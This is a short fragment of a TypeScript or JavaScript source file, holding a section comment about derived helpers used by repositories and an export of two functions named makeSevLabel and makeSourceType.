// ─── Derived helpers used by repositories ─────────────────────────────────────

export { makeSevLabel, makeSourceType };